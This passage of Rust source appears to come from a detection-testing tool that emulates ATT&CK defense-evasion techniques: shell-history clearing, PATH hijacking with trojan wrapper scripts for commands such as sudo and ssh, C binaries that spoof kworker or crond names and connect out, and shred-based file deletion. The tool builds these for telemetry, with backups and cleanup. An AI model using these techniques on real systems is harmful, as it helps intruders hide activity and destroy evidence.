            run.write(&artifacts_json, artifacts_data.to_string().as_bytes())?;
            run.before_a_change();

            let mut total_files_modified = 0;
            let mut total_entries_removed = 0;
            writeln!(log_file, "=== Processing History Files ===\n").unwrap();

            for history_path in &history_files {
                if fs::symlink_metadata(history_path).is_err() {
                    writeln!(log_file, "[SKIP] Skipping {history_path} (does not exist)").unwrap();
                    continue;
                }
                let file_name = Path::new(history_path)
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("unknown");
                let backup_path = format!("{backup_dir}/{file_name}");
                writeln!(log_file, "Processing: {history_path}").unwrap();
                writeln!(
                    log_file,
                    "  Method: {}",
                    if clear_method == "truncate" { "Truncating to 0 bytes" } else { "Filtering suspicious patterns" }
                )
                .unwrap();

                let mut record = || -> Result<(), String> {
                    if let Some(files) = artifacts_data["files_modified"].as_array_mut() {
                        files.push(serde_json::json!({ "path": history_path, "backup_path": backup_path }));
                    }
                    rewrite_whole(&artifacts_json, &artifacts_data.to_string())
                };
                match clear_history_file(history_path, &backup_path, clear_method == "truncate", &mut record) {
                    Ok(None) => {
                        writeln!(log_file, "[SKIP] {history_path} is not this user's own regular file, or another user can change its directory\n").unwrap();
                    }
                    Ok(Some(change)) => {
                        writeln!(log_file, "  [OK] Backed up to: {backup_path}").unwrap();
                        writeln!(log_file, "  Original entries: {}", change.entries).unwrap();
                        writeln!(log_file, "  [OK] Modified history file").unwrap();
                        writeln!(log_file, "  Entries removed: {}", change.removed).unwrap();
                        if !change.samples.is_empty() {
                            writeln!(log_file, "  Sample of removed entries (first 10):").unwrap();
                            for (idx, entry) in change.samples.iter().enumerate() {
                                writeln!(log_file, "    [{idx}] {entry}").unwrap();
                            }
                        }
                        writeln!(log_file).unwrap();
                        total_files_modified += 1;
                        total_entries_removed += change.removed;
                    }
                    Err(e) => {
                        // Every file changed so far goes back now (rc safety
                        // S14).  What could not go back keeps its backup.
                        let undone = restore_histories(&artifacts_json);
                        if let Err(left) = undone {
                            let kept = run.finish();
                            warn!("Keeping the history backups: {}", kept.join(", "));
                            return Err(format!("{e}; not everything was undone: {left}; backups in {backup_dir}"));
                        }
                        run_record::undone();
                        return Err(format!("{e}; the history files changed before it were put back"));
                    }
                }
            }

            writeln!(log_file, "\n=== Summary ===").unwrap();
            writeln!(log_file, "Files modified: {total_files_modified}").unwrap();
            writeln!(log_file, "Total entries removed: {total_entries_removed}").unwrap();
            writeln!(log_file, "Clear method used: {clear_method}").unwrap();
            writeln!(log_file, "\nAll original files backed up to: {backup_dir}").unwrap();
            writeln!(log_file, "Cleanup will restore all files from backup.").unwrap();

            info!("Modified {total_files_modified} history files, removed {total_entries_removed} entries");
            info!("Comprehensive log: {clear_log}");
            info!("Backups stored in: {backup_dir}");

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: history_clear_message(total_files_modified, total_entries_removed, &clear_method, &backup_dir),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("=== Restoring Shell History Files ===");
            // A history file not put back is an Err, and the backups stay
            // (val110 G-1 audit: "[FAIL]", then Ok and the backups deleted).
            let list = artifacts.iter().find(|a| a.contains("history_artifacts_") && a.ends_with(".json"));
            if let Some(list) = list {
                if let Err(e) = restore_histories(list) {
                    warn!("Keeping the history backups: {e}");
                    return Err(e);
                }
            }
            remove_artifacts(artifacts)?;
            info!("=== Shell History Restoration Complete ===");
            Ok(())
        })
    }
}

const HIJACK_DIR: &str = "/tmp/signalbench_path_hijack";

pub struct ModifyEnvironmentVariable {}

#[async_trait]
impl AttackTechnique for ModifyEnvironmentVariable {
    fn info(&self) -> Technique {
        Technique {
            id: "T1574.007".to_string(),
            name: "Path Interception with Trojan Binaries".to_string(),
            description: "Creates REAL trojan binaries that hijack PATH to intercept common commands (ls, ps, whoami, sudo, ssh, curl, wget). Each trojan logs execution details (timestamp, user, PID, arguments) before calling the real binary, generating extensive file execution telemetry for XDR/EDR detection. More trojans = more detectable file executions.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "hijack_directory".to_string(),
                    description: "Directory to store trojan binaries. Default: a new private directory, /tmp/signalbench_path_hijack_<random>. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else".to_string(),
                    required: false,
                    default: Some(HIJACK_DIR.to_string()),
                },
                TechniqueParameter {
                    name: "intercept_log".to_string(),
                    description: "Log file for intercepted command executions (session_id will be appended)".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_path_intercept".to_string()),
                },
            ],
            detection: "Monitor for: PATH modifications, creation of binaries in /tmp or unusual locations, execution of ls/ps/whoami/sudo/ssh/curl/wget from non-standard directories (/tmp), multiple suspicious binary creations with execute permissions, shell scripts wrapping system binaries, and file access patterns to intercept logs.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            // Generate unique session ID for this execution
            let session_id = Uuid::new_v4().to_string()[..8].to_string();

            let requested_dir = param(config, "hijack_directory");

            let intercept_log_base = param(config, "intercept_log")
                .unwrap_or_else(|| "/tmp/signalbench_path_intercept".to_string());

            // Append session_id to log file name
            let intercept_log = format!("{intercept_log_base}_{session_id}.log");

            if dry_run {
                let hijack_dir = requested_dir.unwrap_or_else(|| format!("{HIJACK_DIR}_<random>"));
                info!("[DRY RUN] Would create trojan binaries in {hijack_dir} and hijack PATH");
                info!("[DRY RUN] Session ID: {session_id}");
                info!("[DRY RUN] Would create trojans for: ls, ps, whoami, sudo, ssh, curl, wget");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: Would create 7 trojan binaries (session: {session_id})"
                    ),
                    artifacts: vec![hijack_dir, intercept_log],
                    cleanup_required: false,
                });
            }

            // The directory goes first in this run's PATH: only this run may
            // put a program in it (rc safety S3: a `date` another user had
            // left in /tmp/signalbench_path_hijack ran as root).
            let mut run = RunFiles::new();
            let hijack_dir = run.dir(requested_dir.as_deref(), HIJACK_DIR)?;
            info!("Created trojan directory: {hijack_dir}");
            info!("Session ID: {session_id}");

            // Expanded list of trojans - now includes sudo, ssh, curl, wget
            let trojans = vec!["ls", "ps", "whoami", "sudo", "ssh", "curl", "wget"];
            let mut trojan_specs = Vec::new();

            let mut skipped_trojans: Vec<String> = Vec::new();
            for cmd_name in &trojans {
                // Find the real binary path
                let which_output = Command::new("which")
                    .arg(cmd_name)
                    .output()
                    .await
                    .map_err(|e| format!("Failed to find {cmd_name}: {e}"))?;

                if !which_output.status.success() {
                    warn!("Could not find real binary for {cmd_name}, skipping");
                    skipped_trojans.push(cmd_name.to_string());
                    continue;
                }

                let real_path = String::from_utf8_lossy(&which_output.stdout)
                    .trim()
                    .to_string();

                // Verify the real binary path is not our hijack directory
                if real_path.starts_with(&hijack_dir) {
                    warn!("Real binary path for {cmd_name} is in hijack directory, skipping");
                    continue;
                }

                trojan_specs.push((*cmd_name, real_path));
            }

            let mut created_trojans = Vec::new();

            for (cmd_name, real_path) in &trojan_specs {
                let trojan_path = format!("{hijack_dir}/{cmd_name}");

                // Create the trojan script with enhanced logging
                let trojan_script = format!(
                    r#"#!/bin/sh
# SignalBench PATH Hijacking Trojan - GoCortex.io v1.5.13
# This trojan logs execution details and then calls the real binary
# Session ID: {session_id}

LOG_FILE="{intercept_log}"
TIMESTAMP=$(date -Iseconds)
LOGUSER=${{USER:-$(id -un)}}
PID=$$

# Enhanced logging: timestamp, user, PID, command, and all arguments
echo "[$TIMESTAMP] User: $LOGUSER | PID: $PID | Command: {cmd_name} $*" >> "$LOG_FILE"

# Execute the real binary with all arguments and preserve exit code
{real_path} "$@"
exit $?
"#
                );

                run.script(&trojan_path, &trojan_script)
                    .map_err(|e| format!("Failed to create trojan {cmd_name}: {e}"))?;

                created_trojans.push(trojan_path.clone());
                info!("Created trojan binary: {trojan_path}");
            }

            // Initialise the intercept log with session information
            let mut log_file = run.create(&intercept_log)?;
            writeln!(
                log_file,
                "=== SignalBench PATH Interception Log (GoCortex.io v1.5.13) ==="
            )
            .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "Session ID: {session_id}")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(
                log_file,
                "Session started: {}",
                chrono::Local::now().to_rfc3339()
            )
            .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(
                log_file,
                "Intercepted binaries: ls, ps, whoami, sudo, ssh, curl, wget"
            )
            .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file).map_err(|e| format!("Failed to write to intercept log: {e}"))?;

            // Get original PATH
            let original_path =
                std::env::var("PATH").unwrap_or_else(|_| "/usr/bin:/bin".to_string());
            info!("Original PATH: {original_path}");

            // Document PATH hijacking configuration
            let new_path = format!("{hijack_dir}:{original_path}");
            writeln!(log_file, "=== PATH Hijacking Configuration ===")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "Trojan directory: {hijack_dir}")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "Original PATH: {original_path}")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "Hijacked PATH: {new_path}")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file).map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "To test PATH interception, execute:")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  export PATH={hijack_dir}:$PATH")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  ls -la")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  ps aux")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  whoami")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  sudo -l")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  ssh user@example.com")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  curl https://example.com")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  wget https://example.com/file.txt")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file).map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "All intercepted commands will be logged with:")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  - Timestamp (ISO 8601)")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  - Calling user")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  - Process ID (PID)")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file, "  - Full command line with arguments")
                .map_err(|e| format!("Failed to write to intercept log: {e}"))?;
            writeln!(log_file).map_err(|e| format!("Failed to write to intercept log: {e}"))?;

            drop(log_file); // Close the log file

            // Fire phase: invoke each hijacked command through a PATH-modified
            // shell so the trojan wrappers actually execute. Without this the
            // trojans only exist on disk and never produce process telemetry.
            let invoke_lines: Vec<String> = trojan_specs
                .iter()
                .map(|(name, _)| match *name {
                    "ls" => "ls -la /tmp >/dev/null 2>&1".to_string(),
                    "ps" => "ps aux >/dev/null 2>&1".to_string(),
                    "whoami" => "whoami >/dev/null 2>&1".to_string(),
                    "sudo" => "sudo -n true >/dev/null 2>&1 || true".to_string(),
                    "ssh" => "ssh -V >/dev/null 2>&1 || true".to_string(),
                    "curl" => "curl --version >/dev/null 2>&1 || true".to_string(),
                    "wget" => "wget --version >/dev/null 2>&1 || true".to_string(),
                    other => format!("{other} --help >/dev/null 2>&1 || true"),
                })
                .collect();

            let invoke_script = format!(
                "export PATH={hijack_dir}:$PATH; {}",
                invoke_lines.join("; ")
            );

            info!("Invoking hijacked commands through PATH-modified shell");
            match Command::new("/bin/sh")
                .arg("-c")
                .arg(&invoke_script)
                .limit(Duration::from_secs(60))
                .output()
                .await
            {
                Ok(out) => {
                    let exit = out.status.code().unwrap_or(-1);
                    info!(
                        "Hijacked command invocation completed (exit={exit}, {} commands)",
                        invoke_lines.len()
                    );
                }
                Err(e) => warn!("Failed to invoke hijacked commands: {e}"),
            }

            info!("PATH hijacking executed - trojans intercepted commands via PATH={hijack_dir}:$PATH");
            info!("PATH hijacking telemetry generated:");
            info!(
                "  - {} trojan binaries created ({})",
                created_trojans.len(),
                trojan_names_summary(&created_trojans, &skipped_trojans)
            );
            info!("  - PATH hijacking configured: {new_path}");
            info!("  - Enhanced logging: timestamp, user, PID, full arguments");
            info!("  - Interception ready - commands will be logged when PATH is modified");
            info!("  - Session ID: {session_id}");
            info!("  - Interception log: {intercept_log}");

            let trojan_count = created_trojans.len();
            let trojan_summary = trojan_names_summary(&created_trojans, &skipped_trojans);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!(
                    "Successfully created {trojan_count} trojan binaries ({trojan_summary}) for PATH hijacking. Session: {session_id}. Interception log: {intercept_log}"
                ),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}

/// The trojan names actually created, plus any skipped (val110 PE-09: the
/// message always listed all seven).
pub fn trojan_names_summary(created_paths: &[String], skipped: &[String]) -> String {
    let names: Vec<&str> = created_paths
        .iter()
        .filter_map(|p| Path::new(p).file_name().and_then(|n| n.to_str()))
        .collect();
    let mut out = names.join(", ");
    if !skipped.is_empty() {
        out.push_str(&format!("; skipped, not installed: {}", skipped.join(", ")));
    }
    out
}

/// Whether `pid` shows as `name`: its comm, of which the kernel keeps 15
/// bytes.  (`ps aux` prints the command line, where the renamed process is
/// still /tmp/signalbench_masquerade_<random>/..., and the host's own
/// systemd-journald is found whatever this run did.)
fn shows_as(pid: u32, name: &str) -> bool {
    let kept = &name.as_bytes()[..name.len().min(15)];
    fs::read(format!("/proc/{pid}/comm")).is_ok_and(|comm| comm.strip_suffix(b"\n").unwrap_or(&comm) == kept)
}

/// The C source of one of T1036.003's binaries, which names itself
/// `process_name`.  It extends the masquerade with two activities a real
/// kernel worker, journald, or crond would not perform: writing to a
/// user-path stage file and initiating a TCP SYN to a remote host. These
/// break the invariants behavioural rules rely on (e.g. "kworker never opens
/// a user-space socket") so detection has a signal beyond the spoofed ps name
/// alone.
fn masquerade_source(process_name: &str) -> String {
    format!(
        "#include <stdio.h>\n\
        #include <stdlib.h>\n\
        #include <unistd.h>\n\
        #include <string.h>\n\
        #include <fcntl.h>\n\
        #include <sys/prctl.h>\n\
        #include <sys/socket.h>\n\
        #include <netinet/in.h>\n\
        #include <arpa/inet.h>\n\
        \n\
        int main(int argc, char **argv) {{\n\
            prctl(PR_SET_NAME, \"{process_name}\", 0, 0, 0);\n\
            \n\
            if (argc > 1) {{\n\
                int fd = open(argv[1], O_WRONLY | O_CREAT | O_TRUNC, 0644);\n\
                if (fd >= 0) {{\n\
                    const char *msg = \"{process_name}:stage\\n\";\n\
                    ssize_t n = write(fd, msg, strlen(msg));\n\
                    (void)n;\n\
                    close(fd);\n\
                }}\n\
            }}\n\
            \n\
            if (argc > 2) {{\n\
                int s = socket(AF_INET, SOCK_STREAM, 0);\n\
                if (s >= 0) {{\n\
                    int flags = fcntl(s, F_GETFL, 0);\n\
                    fcntl(s, F_SETFL, flags | O_NONBLOCK);\n\
                    struct sockaddr_in addr;\n\
                    memset(&addr, 0, sizeof(addr));\n\
                    addr.sin_family = AF_INET;\n\
                    addr.sin_port = htons(80);\n\
                    if (inet_aton(argv[2], &addr.sin_addr) != 0) {{\n\
                        connect(s, (struct sockaddr *)&addr, sizeof(addr));\n\
                    }}\n\
                    close(s);\n\
                }}\n\
            }}\n\
            \n\
            sleep(10);\n\
            return 0;\n\
        }}\n"
    )
}

/// gcc's arguments for it.  gnu99, not c99: glibc hides inet_aton from a
/// strict c99 program, and since gcc 14 (Debian 13, RHEL 10) a function
/// nobody declared is an error, not a warning.
fn masquerade_gcc<'a>(source: &'a str, binary: &'a str) -> [&'a str; 4] {
    [source, "-o", binary, "-std=gnu99"]
}

pub struct MasqueradingAsCrond {}

#[async_trait]
impl AttackTechnique for MasqueradingAsCrond {
    // Compiles renamed C binaries to masquerade as crond; gcc is the core
    // mechanism and the technique hard-fails (return Err) without it.
    fn required_tools(&self) -> Vec<&'static str> {
        vec!["gcc"]
    }

    fn info(&self) -> Technique {
        Technique {
            id: "T1036.003".to_string(),
            name: "Masquerading as Linux System Process".to_string(),
            description: "Compiles REAL C binaries with misleading names that masquerade as legitimate system processes including [kworker/0:0], systemd-journald, and crond. Uses prctl(PR_SET_NAME) for process name spoofing so processes appear as genuine system services in ps output. Each binary sleeps for 10 seconds whilst masquerading. Executes binaries, verifies spoofed names appear in ps aux output, and provides complete cleanup including process termination and binary/source removal.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![],
            detection: "Monitor for C compilation (gcc/clang) of small binaries, execution of binaries from /tmp with system-like names, prctl() system calls for PR_SET_NAME, processes in ps output with suspicious parent processes or working directories, and binaries named after kernel workers or system daemons in unusual locations.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, _config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let id = Uuid::new_v4().simple().to_string();
            const WORK_DIR: &str = "/tmp/signalbench_masquerade";

            if dry_run {
                info!("[DRY RUN] Would compile REAL C binaries with process name spoofing:");
                info!("[DRY RUN]   - [kworker/0:0] (kernel worker spoofing)");
                info!("[DRY RUN]   - systemd-journald (systemd service spoofing)");
                info!("[DRY RUN]   - crond (cron daemon spoofing)");
                info!("[DRY RUN]   - Uses prctl(PR_SET_NAME) for process name manipulation");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would compile and execute REAL masquerading binaries"
                        .to_string(),
                    artifacts: vec![format!("{WORK_DIR}_<random>")],
                    cleanup_required: false,
                });
            }

            let mut run = RunFiles::new();
            let work_dir = run.dir(None, WORK_DIR)?;
            info!("Creating process masquerading binaries in {work_dir}");

            let mut binaries_created = Vec::new();
            let mut running_pids = Vec::new();
            let mut renamed: Vec<(u32, &str)> = Vec::new();

            let binaries = vec![
                ("[kworker/0:0]", "kworker"),
                ("systemd-journald", "systemd_journald"),
                ("crond", "crond"),
            ];

            info!(
                "Compiling {} C binaries with process name spoofing",
                binaries.len()
            );

            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;

            // All compiled first: an error here has started nothing.
            let mut compiled = Vec::new();
            for (spoof_name, safe_filename) in &binaries {
                let source_file = format!("{work_dir}/{safe_filename}.c");
                let binary_file = format!("{work_dir}/{safe_filename}");
                let stage_file = format!("{work_dir}/.stage-{safe_filename}");

                run.write(&source_file, masquerade_source(spoof_name).as_bytes())
                    .map_err(|e| format!("Failed to write C source for {spoof_name}: {e}"))?;

                info!("Compiling {spoof_name} binary with gcc");
                let compile_output = Command::new("gcc")
                    .args(masquerade_gcc(&source_file, &binary_file))
                    .output()
                    .await
                    .map_err(|e| format!("Failed to compile {spoof_name}: {e}"))?;

                if !compile_output.status.success() {
                    let stderr = String::from_utf8_lossy(&compile_output.stderr);
                    return Err(format!("Compilation failed for {spoof_name}: {stderr}"));
                }
                compiled.push((*spoof_name, *safe_filename, binary_file, stage_file));
            }

            // Then started; each ends by itself after 10 s, and nothing from
            // here on is an error, so cleanup always stops them.
            for (spoof_name, safe_filename, binary_file, stage_file) in &compiled {
                info!(
                    "Executing masquerading binary: {safe_filename} (will appear as {spoof_name})"
                );
                let started = Command::new(binary_file)
                    .arg(stage_file)
                    .arg(&sinkhole_ip)
                    .spawn()
                    .map(|child| child.id());
                match started {
                    Ok(Some(pid)) => {
                        running_pids.push(pid);
                        renamed.push((pid, *spoof_name));
                        binaries_created.push(format!("{safe_filename} -> {spoof_name}"));
                        info!(
                            "[OK] Binary running with PID {pid}, spoofing as {spoof_name}, stage {stage_file}, connect {sinkhole_ip}:80"
                        );
                    }
                    Ok(None) => warn!("{spoof_name} ended at once"),
                    Err(e) => warn!("Failed to execute {spoof_name}: {e}"),
                }

                tokio::time::sleep(Duration::from_millis(500)).await;
            }

            info!("Verifying process masquerading");
            // As an analyst would look; what counts is each one's comm
            if let Err(e) = Command::new("ps").args(["aux"]).output().await {
                warn!("Failed to run ps: {e}");
            }
            let mut verified_count = 0;
            for (pid, spoof_name) in &renamed {
                if shows_as(*pid, spoof_name) {
                    info!("[OK] Verified: PID {pid} shows as '{spoof_name}'");
                    verified_count += 1;
                } else {
                    warn!("[WARN] Warning: PID {pid} does not show as '{spoof_name}'");
                }
            }

            info!(
                "Masquerading complete: {} binaries running, {} verified by their process name",
                running_pids.len(),
                verified_count
            );

            let mut artifacts: Vec<String> =
                running_pids.iter().map(|pid| format!("pid_{pid}")).collect();
            artifacts.extend(run.finish());
            Ok(SimulationResult {
                technique_id: self.info().id,
                success: !binaries_created.is_empty(),
                message: format!("Successfully created and executed {} masquerading binaries ({} verified): {} (session: {})", binaries_created.len(), verified_count, binaries_created.join(", "), id),
                artifacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            let (pids, files): (Vec<String>, Vec<String>) =
                artifacts.iter().cloned().partition(|a| a.starts_with("pid_"));
            let work_dir = files.iter().find(|a| Path::new(a).is_dir());
            for pid in pids.iter().filter_map(|a| a.trim_start_matches("pid_").parse::<u32>().ok()) {
                // Only while it is still the binary this run made: they end
                // after 10 s, and the pid may be anybody's by now.
                if !work_dir.is_some_and(|dir| still_ours(pid, dir)) {
                    continue;
                }
                info!("Terminating masquerading process PID {pid}");
                Command::new("kill").args(["-9", &pid.to_string()]).output().await.ok();
                tokio::time::sleep(Duration::from_millis(100)).await;
            }
            remove_artifacts(&files)
        })
    }
}

pub struct FileDeletion {}

#[async_trait]
impl AttackTechnique for FileDeletion {
    fn info(&self) -> Technique {
        Technique {
            id: "T1070.004".to_string(),
            name: "File Deletion".to_string(),
            description: "Creates test files in a private /tmp/signalbench_deletion_test_<random>/, backs them up to /tmp/signalbench_deletion_backup_<random>/ BEFORE deletion, then demonstrates multiple secure deletion methods including shred -uvz -n 3 (3 overwrite passes), rm -f, and wipe (if available). Simulates log tampering by creating and deleting entries in test log files. Demonstrates anti-forensics metadata clearing techniques. FULLY REVERSIBLE with complete restoration from backups and cleanup of all test files.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "test_files_count".to_string(),
                    description: "Number of test files to create for deletion testing (default: 10)".to_string(),
                    required: false,
                    default: Some("10".to_string()),
                },
                TechniqueParameter {
                    name: "use_shred".to_string(),
                    description: "Use shred for secure deletion (default: true)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "simulate_log_tampering".to_string(),
                    description: "Create and delete test log files (default: true)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for shred command execution, unusual deletion of log files, metadata manipulation operations, rapid file creation/deletion patterns, access to /var/log/ with write permissions, and systematic file destruction patterns. Watch for tools that overwrite files before deletion.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let test_files_count = config
                .parameters
                .get("test_files_count")
                .unwrap_or(&"10".to_string())
                .parse::<usize>()
                .unwrap_or(10)
                .min(50);

            let use_shred = config
                .parameters
                .get("use_shred")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            let simulate_log_tampering = config
                .parameters
                .get("simulate_log_tampering")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            let session_id = Uuid::new_v4().to_string().replace("-", "");
            const TEST_DIR: &str = "/tmp/signalbench_deletion_test";
            const BACKUP_DIR: &str = "/tmp/signalbench_deletion_backup";
            let default_log = format!("/tmp/signalbench_deletion_{session_id}.log");

            if dry_run {
                info!("[DRY RUN] Would demonstrate file deletion techniques:");
                info!("[DRY RUN]   Test files: {test_files_count}");
                info!("[DRY RUN]   Use shred: {use_shred}");
                info!("[DRY RUN]   Log tampering: {simulate_log_tampering}");
                info!("[DRY RUN]   Test directory: {TEST_DIR}_<random>");
                info!("[DRY RUN]   Backup directory: {BACKUP_DIR}_<random>");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would demonstrate secure file deletion with shred, rm, and log tampering".to_string(),
                    artifacts: vec![
                        format!("{TEST_DIR}_<random>"),
                        format!("{BACKUP_DIR}_<random>"),
                        default_log,
                    ],
                    cleanup_required: false,
                });
            }

            info!("Starting file deletion demonstration (Session: {session_id})...");

            // Two private directories; what is made in them needs no further
            // care, nobody else can reach it.
            let mut run = RunFiles::new();
            let test_dir = run.dir(None, TEST_DIR)?;
            let backup_dir = run.dir(None, BACKUP_DIR)?;
            let (_, mut log) = run.log(None, &default_log)?;

            writeln!(log, "=== SignalBench File Deletion Demonstration ===").unwrap();
            writeln!(log, "Session ID: {session_id}").unwrap();
            writeln!(log, "Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(log).unwrap();

            // Phase 1: Create test files with sensitive-looking names
            info!("Phase 1: Creating {test_files_count} test files...");
            writeln!(log, "=== Phase 1: Test File Creation ===").unwrap();

            let sensitive_names = [
                "credentials.txt",
                "passwords.db",
                "secret_key.pem",
                "api_tokens.conf",
                "sensitive_data.sql",
                "user_passwords.txt",
                "ssh_private_key",
                "database_backup.sql",
                "company_secrets.txt",
                "access_tokens.json",
            ];

            let mut created_files = Vec::new();
            for i in 0..test_files_count {
                let file_name = if i < sensitive_names.len() {
                    sensitive_names[i]
                } else {
                    &format!("sensitive_file_{i}.txt")
                };

                let file_path = format!("{test_dir}/{file_name}");
                let content = format!(
                    "SENSITIVE TEST DATA - Session {}\nFile: {}\nCreated: {}\nThis is test data for file deletion demonstration.\nPassword: test_password_{}\nAPI_KEY: FAKE_KEY_{}\n",
                    session_id,
                    file_name,
                    chrono::Local::now(),
                    i,
                    i
                );

                fs::write(&file_path, content.as_bytes())
                    .map_err(|e| format!("Failed to create test file: {e}"))?;

                created_files.push(file_path.clone());
                writeln!(log, "Created: {file_name}").unwrap();
            }

            info!("Created {} test files", created_files.len());
            writeln!(log, "Total files created: {}", created_files.len()).unwrap();
            writeln!(log).unwrap();

            // Phase 2: Backup test files BEFORE deletion
            info!("Phase 2: Backing up test files to {backup_dir}...");
            writeln!(log, "=== Phase 2: File Backup ===").unwrap();

            for file_path in &created_files {
                let file_name = Path::new(file_path).file_name().unwrap().to_str().unwrap();
                let backup_path = format!("{backup_dir}/{file_name}");

                fs::copy(file_path, &backup_path)
                    .map_err(|e| format!("Failed to backup file: {e}"))?;

                writeln!(log, "Backed up: {file_name} -> {backup_path}").unwrap();
            }

            info!("Backed up {} files", created_files.len());
            writeln!(log).unwrap();

            // Phase 3: Demonstrate deletion methods
            info!("Phase 3: Demonstrating file deletion methods...");
            writeln!(log, "=== Phase 3: File Deletion Methods ===").unwrap();

            let mut deletion_results = Vec::new();
            let force_mode = config.force;

            if force_mode {
                info!("[T1070.004] [FORCE] Force mode - will attempt ALL deletion methods (shred, wipe, rm) for each file");
                writeln!(log, "[FORCE] Force mode enabled - attempting ALL deletion methods for maximum telemetry").unwrap();
            }

            // Check if shred is available
            let shred_available = Command::new("which")
                .arg("shred")
                .output()
                .await
                .map(|o| o.status.success())
                .unwrap_or(false);

            writeln!(log, "shred available: {shred_available}").unwrap();

            // Check if wipe is available
            let wipe_available = Command::new("which")
                .arg("wipe")
                .output()
                .await
                .map(|o| o.status.success())
                .unwrap_or(false);

            writeln!(log, "wipe available: {wipe_available}").unwrap();
            writeln!(log).unwrap();

            // Delete files using different methods
            // Force mode: run ALL methods for each file (maximum telemetry)
            // Normal mode: cycle between methods
            for (idx, file_path) in created_files.iter().enumerate() {
                let file_name = Path::new(file_path).file_name().unwrap().to_str().unwrap();

                // Force mode: attempt ALL deletion methods for maximum telemetry
                // (each method will fail after the first succeeds, but the ATTEMPT generates detection)
                let use_shred_for_file = if force_mode {
                    (use_shred && shred_available) || force_mode
                } else {
                    idx % 3 == 0 && use_shred && shred_available
                };

                let use_wipe_for_file = if force_mode {
                    wipe_available || force_mode
                } else {
                    idx % 3 == 1 && wipe_available
                };

                let use_rm_for_file =
                    force_mode || idx % 3 == 2 || (!use_shred_for_file && !use_wipe_for_file);

                // Method 1: shred with 3 overwrite passes
                if use_shred_for_file {
                    if force_mode && !shred_available {
                        info!(
                            "[T1070.004] [FORCE] Attempting shred despite not being found on PATH"
                        );
                    }
                    info!("Shredding file: {file_name} (3 passes)");
                    writeln!(log, "Deleting {file_name} using shred -uvz -n 3").unwrap();

                    let shred_output = Command::new("shred")
                        .args(["-uvz", "-n", "3", file_path])
                        .output()
                        .await;

                    match shred_output {
                        Ok(output) if output.status.success() => {
                            deletion_results.push((
